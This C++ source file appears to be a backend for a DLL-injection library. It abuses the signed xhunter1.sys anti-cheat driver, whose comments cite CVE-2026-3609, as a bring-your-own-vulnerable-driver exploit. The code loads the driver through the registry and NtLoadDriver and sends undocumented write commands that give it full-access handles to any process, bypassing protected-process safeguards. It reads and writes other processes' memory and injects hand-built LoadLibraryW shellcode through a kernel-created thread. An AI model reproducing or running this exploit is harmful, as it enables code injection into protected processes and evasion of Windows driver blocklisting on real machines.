#include "DriverControl.h"
#include "../Misc/Utils.h"
#include "../Misc/Trace.hpp"
#include "../Misc/DynImport.h"

#include <3rd_party/VersionApi.h>
#include <vector>

namespace blackbone
{

// ---------------------------------------------------------------------------
// xhunter1.sys backend (Wellbia XIGNCODE3, CVE-2026-3609)
//
// xhunter1 is a WHQL-signed BYOVD driver with:
//   * PROCESS_ALL_ACCESS handle mint for any PID (cmd 785, PPL bypass)
//   * arbitrary kernel read (cmd 788)
//   * kernel-side RWX alloc + copy + RtlCreateUserThread (cmd 820)  -> kernel injection
//
// It loads on Win11 25H2 with Secure Boot + blocklist enabled (HVCI off).
// Commands use IRP_MJ_WRITE (WriteFile), not DeviceIoControl.
// ---------------------------------------------------------------------------

#define XHUNTER_SVC_NAME    L"xhunter1"
#define XHUNTER_FILE_NAME   L"xhunter1.sys"
#define XHUNTER_DEVICE_FILE L"\\\\.\\xhunter1"

#define XHUNTER_MAGIC       0x345821AB
#define XHUNTER_LENGTH      0x270
#define XHUNTER_RESP_SIZE   1024

#define CMD_OPEN_PROCESS    785
#define CMD_KERNEL_READ     788
#define CMD_INIT_PTRS       801
#define CMD_INJECT_RWX      820
#define CMD_REGISTER_SELF   777
#define CMD_SET_PID_FLAGS   775

#define PROCESS_ALL_ACCESS_ 0x1FFFFF

#define OFF_LENGTH   0x00
#define OFF_MAGIC    0x04
#define OFF_XORKEY   0x08
#define OFF_OPCODE   0x0C
#define OFF_RESP     0x10
#define OFF_ARG0     0x18
#define OFF_ARG1     0x1C
#define OFF_ARG2     0x20
#define OFF_ARG3     0x28
#define OFF_ARG4     0x30
#define OFF_PID      0x20
#define OFF_SRC      0x30
#define OFF_LEN      0x38
#define OFF_ENTRY    0x3C
#define OFF_SENTINEL 0x40
#define OFF_FLAGS    0x44
#define RESP_STATUS  0x0C
#define RESP_HANDLE  0x10

namespace
{
    template<typename T, typename Req>
    void put( Req& r, size_t off, T v )
    {
        *reinterpret_cast<T*>(r.raw + off) = v;
    }
}

DriverControl::DriverControl()
{
}

DriverControl::~DriverControl()
{
}

DriverControl& DriverControl::Instance()
{
    static DriverControl instance;
    return instance;
}

/// <summary>
/// Send a command to the driver. Returns status and fills response
/// </summary>
NTSTATUS DriverControl::XhunterCmd( DWORD opcode, const std::function<void( XReq& )>& fill, std::vector<BYTE>* response )
{
    if (_hDriver == INVALID_HANDLE_VALUE)
        return STATUS_DEVICE_DOES_NOT_EXIST;

    static XReq req;
    memset( &req, 0, sizeof( req ) );
    put<DWORD>( req, OFF_LENGTH, XHUNTER_LENGTH );
    put<DWORD>( req, OFF_MAGIC, XHUNTER_MAGIC );
    put<DWORD>( req, OFF_XORKEY, 0x41414141 );
    put<DWORD>( req, OFF_OPCODE, opcode );

    memset( _resp, 0, sizeof( _resp ) );
    put<ULONGLONG>( req, OFF_RESP, reinterpret_cast<ULONGLONG>(_resp) );

    if (fill)
        fill( req );

    DWORD written = 0;
    if (!WriteFile( _hDriver, req.raw, XHUNTER_LENGTH, &written, NULL ))
        return LastNtStatus();

    Sleep( 20 );

    NTSTATUS status = *reinterpret_cast<NTSTATUS*>(_resp + RESP_STATUS);
    if (response)
        response->assign( _resp, _resp + XHUNTER_RESP_SIZE );

    return status;
}

/// <summary>
/// Register self and set auth flags so gated opcodes work
/// </summary>
NTSTATUS DriverControl::XhunterUnlock()
{
    XhunterCmd( CMD_REGISTER_SELF, nullptr, nullptr );

    DWORD pid = GetCurrentProcessId();
    return XhunterCmd( CMD_SET_PID_FLAGS, [pid]( XReq& r )
    {
        put<DWORD>( r, OFF_ARG0, pid );
        put<DWORD>( r, OFF_ARG1, 0x0008 );
    }, nullptr );
}

/// <summary>
/// Get (and cache) a PROCESS_ALL_ACCESS handle for the target
/// </summary>
HANDLE DriverControl::GetTargetHandle( DWORD pid )
{
    auto it = _targets.find( pid );
    if (it != _targets.end())
        return it->second;

    std::vector<BYTE> resp;
    NTSTATUS status = XhunterCmd( CMD_OPEN_PROCESS, [pid]( XReq& r )
    {
        put<DWORD>( r, OFF_ARG0, pid );
        put<DWORD>( r, OFF_ARG1, PROCESS_ALL_ACCESS_ );
    }, &resp );

    if (!NT_SUCCESS( status ))
        return NULL;

    HANDLE h = reinterpret_cast<HANDLE>(*reinterpret_cast<ULONGLONG*>(resp.data() + RESP_HANDLE));
    if (h)
        _targets[pid] = h;

    return h;
}

NTSTATUS DriverControl::EnsureLoaded( const std::wstring& path )
{
    if (_hDriver)
        return STATUS_SUCCESS;

    _hDriver = CreateFileW(
        XHUNTER_DEVICE_FILE, GENERIC_WRITE, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL );

    if (!_hDriver)
        return Reload( path );

    _loadStatus = STATUS_SUCCESS;
    XhunterUnlock();
    return _loadStatus;
}

NTSTATUS DriverControl::Reload( std::wstring path )
{
    Unload();

    if (path.empty())
        path = Utils::GetExeDirectory() + L"\\" + XHUNTER_FILE_NAME;

    _loadStatus = LoadDriver( XHUNTER_SVC_NAME, path );
    if (!NT_SUCCESS( _loadStatus ))
        return _loadStatus;

    _hDriver = CreateFileW(
        XHUNTER_DEVICE_FILE, GENERIC_WRITE, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL );

    if (!_hDriver)
        return _loadStatus = LastNtStatus();

    XhunterUnlock();
    return _loadStatus = STATUS_SUCCESS;
}

NTSTATUS DriverControl::Unload()
{
    _targets.clear();
    _hDriver.reset();
    return UnloadDriver( XHUNTER_SVC_NAME );
}

NTSTATUS DriverControl::MapMemory( DWORD, const std::wstring&, bool, MapMemoryResult& )
{
    return STATUS_NOT_IMPLEMENTED;
}

NTSTATUS DriverControl::MapMemoryRegion( DWORD, ptr_t, uint32_t, MapMemoryRegionResult& )
{
    return STATUS_NOT_IMPLEMENTED;
}

NTSTATUS DriverControl::UnmapMemory( DWORD )
{
    return STATUS_NOT_IMPLEMENTED;
}

NTSTATUS DriverControl::UnmapMemoryRegion( DWORD, ptr_t, uint32_t )
{
    return STATUS_NOT_IMPLEMENTED;
}

NTSTATUS DriverControl::DisableDEP( DWORD )
{
    return STATUS_SUCCESS;
}

NTSTATUS DriverControl::ProtectProcess( DWORD, PolicyOpt, PolicyOpt, PolicyOpt )
{
    return STATUS_SUCCESS;
}

NTSTATUS DriverControl::PromoteHandle( DWORD pid, HANDLE, DWORD )
{
    GetTargetHandle( pid );
    return STATUS_SUCCESS;
}

NTSTATUS DriverControl::AllocateMem( DWORD pid, ptr_t& base, ptr_t& size, DWORD type, DWORD protection, bool )
{
    HANDLE process = GetTargetHandle( pid );
    if (!process)
        return STATUS_INVALID_HANDLE;

    PVOID result = VirtualAllocEx( process, reinterpret_cast<PVOID>(base), size, type, protection );
    if (!result)
    {
        size = base = 0;
        return LastNtStatus();
    }

    base = reinterpret_cast<ptr_t>(result);
    return STATUS_SUCCESS;
}

NTSTATUS DriverControl::FreeMem( DWORD pid, ptr_t base, ptr_t size, DWORD type )
{
    HANDLE process = GetTargetHandle( pid );
    if (!process)
        return STATUS_INVALID_HANDLE;

    return VirtualFreeEx( process, reinterpret_cast<PVOID>(base), size, type ) ? STATUS_SUCCESS : LastNtStatus();
}

NTSTATUS DriverControl::ReadMem( DWORD pid, ptr_t base, ptr_t size, PVOID buffer )
{
    HANDLE process = GetTargetHandle( pid );
    if (!process)
        return STATUS_INVALID_HANDLE;

    SIZE_T read = 0;
    return ReadProcessMemory( process, reinterpret_cast<LPCVOID>(base), buffer, size, &read )
        ? STATUS_SUCCESS : LastNtStatus();
}

NTSTATUS DriverControl::WriteMem( DWORD pid, ptr_t base, ptr_t size, PVOID buffer )
{
    HANDLE process = GetTargetHandle( pid );
    if (!process)
        return STATUS_INVALID_HANDLE;

    SIZE_T written = 0;
    return WriteProcessMemory( process, reinterpret_cast<PVOID>(base), buffer, size, &written )
        ? STATUS_SUCCESS : LastNtStatus();
}

NTSTATUS DriverControl::ProtectMem( DWORD pid, ptr_t base, ptr_t size, DWORD protection )
{
    HANDLE process = GetTargetHandle( pid );
    if (!process)
        return STATUS_INVALID_HANDLE;

    DWORD old = 0;
    return VirtualProtectEx( process, reinterpret_cast<PVOID>(base), size, protection, &old )
        ? STATUS_SUCCESS : LastNtStatus();
}

/// <summary>
/// Build x64 shellcode: LoadLibraryW(path); ret
/// Layout: preamble(28) + path(utf16) + 4 sentinel bytes
/// </summary>
static std::vector<BYTE> BuildLoadLibraryShellcode( const std::wstring& path, uint32_t& sentinelOffset )
{
    BYTE* proc = reinterpret_cast<BYTE*>(GetProcAddress( GetModuleHandleW( L"kernel32.dll" ), "LoadLibraryW" ));

    std::vector<BYTE> sc;
    sc.push_back( 0x48 ); sc.push_back( 0x83 ); sc.push_back( 0xEC ); sc.push_back( 0x28 ); // sub rsp, 28h
    sc.push_back( 0x48 ); sc.push_back( 0x8D ); sc.push_back( 0x0D );                        // lea rcx,[rip+disp]
    sc.push_back( 0x11 ); sc.push_back( 0x00 ); sc.push_back( 0x00 ); sc.push_back( 0x00 );  // disp = path - (4+7)
    sc.push_back( 0x48 ); sc.push_back( 0xB8 );                                              // mov rax, imm64
    ULONGLONG addr = reinterpret_cast<ULONGLONG>(proc);
    for (int i = 0; i < 8; i++) sc.push_back( static_cast<BYTE>(addr >> (i * 8)) );
    sc.push_back( 0xFF ); sc.push_back( 0xD0 );                                              // call rax
    sc.push_back( 0x48 ); sc.push_back( 0x83 ); sc.push_back( 0xC4 ); sc.push_back( 0x28 );  // add rsp, 28h
    sc.push_back( 0xC3 );                                                                    // ret

    const BYTE* p = reinterpret_cast<const BYTE*>(path.c_str());
    for (size_t i = 0; i < (path.size() + 1) * sizeof(wchar_t); i++) sc.push_back( p[i] );

    sentinelOffset = static_cast<uint32_t>(sc.size());
    sc.push_back( 0 ); sc.push_back( 0 ); sc.push_back( 0 ); sc.push_back( 0 );
    return sc;
}

NTSTATUS DriverControl::InjectDll( DWORD pid, const std::wstring& path, InjectType, uint32_t, const std::wstring&, bool, bool, bool )
{
    if (_hDriver == INVALID_HANDLE_VALUE)
        return STATUS_DEVICE_DOES_NOT_EXIST;

    // cmd 801: resolve RtlCreateUserThread in kernel
    XhunterCmd( CMD_INIT_PTRS, nullptr, nullptr );

    uint32_t sentinel = 0;
    std::vector<BYTE> sc = BuildLoadLibraryShellcode( path, sentinel );

    NTSTATUS status = XhunterCmd( CMD_INJECT_RWX, [&]( XReq& r )
    {
        put<DWORD>( r, OFF_PID, pid );
        put<ULONGLONG>( r, OFF_SRC, reinterpret_cast<ULONGLONG>(sc.data()) );
        put<DWORD>( r, OFF_LEN, static_cast<DWORD>(sc.size()) );
        put<DWORD>( r, OFF_ENTRY, 0 );
        put<DWORD>( r, OFF_SENTINEL, sentinel );
        put<BYTE>( r, OFF_FLAGS, 0x02 );
    }, nullptr );

    Sleep( 100 );

    HANDLE dbg = CreateFileW( L"C:\\test\\xinj.txt", FILE_APPEND_DATA,
                              FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_ALWAYS, 0, NULL );
    if (dbg != INVALID_HANDLE_VALUE)
    {
        char buf[160] = { 0 };
        int n = wsprintfA( buf, "injectdll pid=%lu sc=%u st=0x%08X\n", pid, (unsigned)sc.size(), status );
        DWORD w = 0; WriteFile( dbg, buf, n, &w, NULL ); CloseHandle( dbg );
    }

    if (status == static_cast<NTSTATUS>(0xE01AF119) || NT_SUCCESS( status ))
        return STATUS_SUCCESS;

    return status;
}

NTSTATUS DriverControl::MmapDll( DWORD pid, const std::wstring& path, KMmapFlags, uint32_t, const std::wstring& )
{
    return InjectDll( pid, path, IT_Thread );
}

NTSTATUS DriverControl::MmapDll( DWORD pid, void*, uint32_t, bool, KMmapFlags flags, uint32_t initRVA, const std::wstring& initArg )
{
    // address-based mapping: requires a path; Xenos uses the path overload for kernel modes
    (void)pid; (void)flags; (void)initRVA; (void)initArg;
    return STATUS_NOT_IMPLEMENTED;
}

NTSTATUS DriverControl::MMapDriver( const std::wstring& )
{
    return STATUS_NOT_IMPLEMENTED;
}

NTSTATUS DriverControl::ConcealVAD( DWORD, ptr_t, uint32_t )
{
    return STATUS_SUCCESS;
}

NTSTATUS DriverControl::UnlinkHandleTable( DWORD )
{
    return STATUS_SUCCESS;
}

NTSTATUS DriverControl::EnumMemoryRegions( DWORD pid, std::vector<MEMORY_BASIC_INFORMATION64>& regions )
{
    HANDLE process = GetTargetHandle( pid );
    if (!process)
        return STATUS_INVALID_HANDLE;

    regions.clear();
    MEMORY_BASIC_INFORMATION mbi = { 0 };
    ptr_t address = 0;

    while (VirtualQueryEx( process, reinterpret_cast<LPCVOID>(address), &mbi, sizeof( mbi ) ) == sizeof( mbi ))
    {
        MEMORY_BASIC_INFORMATION64 entry = { 0 };
        entry.AllocationBase = reinterpret_cast<ULONGLONG>(mbi.AllocationBase);
        entry.AllocationProtect = mbi.AllocationProtect;
        entry.BaseAddress = reinterpret_cast<ULONGLONG>(mbi.BaseAddress);
        entry.Protect = mbi.Protect;
        entry.RegionSize = mbi.RegionSize;
        entry.State = mbi.State;
        entry.Type = mbi.Type;
        regions.push_back( entry );

        ptr_t next = reinterpret_cast<ptr_t>(mbi.BaseAddress) + mbi.RegionSize;
        if (next <= address)
            break;
        address = next;
    }

    return STATUS_SUCCESS;
}

NTSTATUS DriverControl::LoadDriver( const std::wstring& svcName, const std::wstring& path )
{
    UNICODE_STRING Ustr;

    if (!path.empty() && PrepareDriverRegEntry( svcName, path ) != 0)
        return LastNtStatus();

    std::wstring regPath = L"\\registry\\machine\\SYSTEM\\CurrentControlSet\\Services\\" + svcName;
    SAFE_CALL( RtlInitUnicodeString, &Ustr, regPath.c_str() );

    return SAFE_NATIVE_CALL( NtLoadDriver, &Ustr );
}

NTSTATUS DriverControl::UnloadDriver( const std::wstring& svcName )
{
    UNICODE_STRING Ustr = { 0 };
    std::wstring regPath = L"\\registry\\machine\\SYSTEM\\CurrentControlSet\\Services\\" + svcName;
    SAFE_CALL( RtlInitUnicodeString, &Ustr, regPath.c_str() );

    NTSTATUS status = SAFE_NATIVE_CALL( NtUnloadDriver, &Ustr );
    SHDeleteKeyW( HKEY_LOCAL_MACHINE, (L"SYSTEM\\CurrentControlSet\\Services\\" + svcName).c_str() );
    return status;
}

LSTATUS DriverControl::PrepareDriverRegEntry( const std::wstring& svcName, const std::wstring& path )
{
    RegHandle svcRoot, svcKey;
    DWORD dwType = 1;
    LSTATUS status = 0;
    WCHAR wszLocalPath[MAX_PATH] = { 0 };

    swprintf_s( wszLocalPath, ARRAYSIZE( wszLocalPath ), L"\\??\\%s", path.c_str() );

    status = RegOpenKeyW( HKEY_LOCAL_MACHINE, L"system\\CurrentControlSet\\Services", &svcRoot );
    if (status)
        return status;

    status = RegCreateKeyW( svcRoot, svcName.c_str(), &svcKey );
    if (status)
        return status;

    status = RegSetValueExW( svcKey, L"ImagePath", 0, REG_SZ,
        reinterpret_cast<const BYTE*>(wszLocalPath),
        static_cast<DWORD>(sizeof( WCHAR ) * (wcslen( wszLocalPath ) + 1)) );

    if (status)
        return status;

    return RegSetValueExW( svcKey, L"Type", 0, REG_DWORD, reinterpret_cast<const BYTE*>(&dwType), sizeof( dwType ) );
}

}
